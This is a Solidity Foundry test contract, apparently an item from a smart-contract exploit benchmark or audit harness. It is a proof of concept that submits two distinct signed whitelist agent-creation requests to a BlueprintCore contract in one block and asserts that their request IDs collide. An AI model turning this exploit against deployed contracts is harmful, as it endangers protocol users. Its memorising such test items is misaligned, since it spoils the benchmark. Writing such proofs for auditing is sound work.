// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L11_r1 is ExhibitHarness {
    uint256 private constant SIGNER_PK = 0xA11CE;
    string private constant PROP = "cHJvcG9zYWwtYmFzZTY0";
    string private constant URL1 = "https://api1.crestal.network";
    string private constant URL2 = "https://api2.crestal.network";

    function _setupEnv(address signer) internal {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
        nft.mint(signer, 2);
        blueprint.addWhitelistAddress(signer);
    }

    function _sign(bytes32 pid, string memory url) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROP, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address signer = vm.addr(SIGNER_PK);
        address relayer = makeAddr("relayer");

        // admin puts protocol into realistic state: NFT contract + whitelisted user
        _setupEnv(signer);

        bytes32 pid1 = keccak256("whitelist-project-1");
        bytes32 pid2 = keccak256("whitelist-project-2");
        bytes memory sig1 = _sign(pid1, URL1);
        bytes memory sig2 = _sign(pid2, URL2);

        // relayer submits first signed whitelist agent request
        vm.startPrank(relayer);
        bytes32 rid1 =
            blueprint.createAgentWithWhitelistUsersWithSig(pid1, PROP, workerAddress, URL1, 1, sig1);
        vm.stopPrank();

        assertTrue(rid1 != 0, "first request failed");
        assertTrue(blueprint.isWhitelistUser(signer), "signer not whitelisted after first request");

        // same block: relayer submits the second, distinct signed payload
        bytes memory data2 = abi.encodeCall(
            BlueprintCore.createAgentWithWhitelistUsersWithSig, (pid2, PROP, workerAddress, URL2, 2, sig2)
        );
        bool ok = _bypass("whitelistSecondAgentSameBlock", address(blueprint), data2);
        assertTrue(ok, "second whitelist agent creation reverted, no collision possible");

        // if it went through, the two distinct requests must have produced the same requestID
        bytes32 rid2 = blueprint.latestDeploymentRequestID(signer);
        assertEq(rid1, rid2, "requestIDs did not collide across the two signed requests");
    }
}
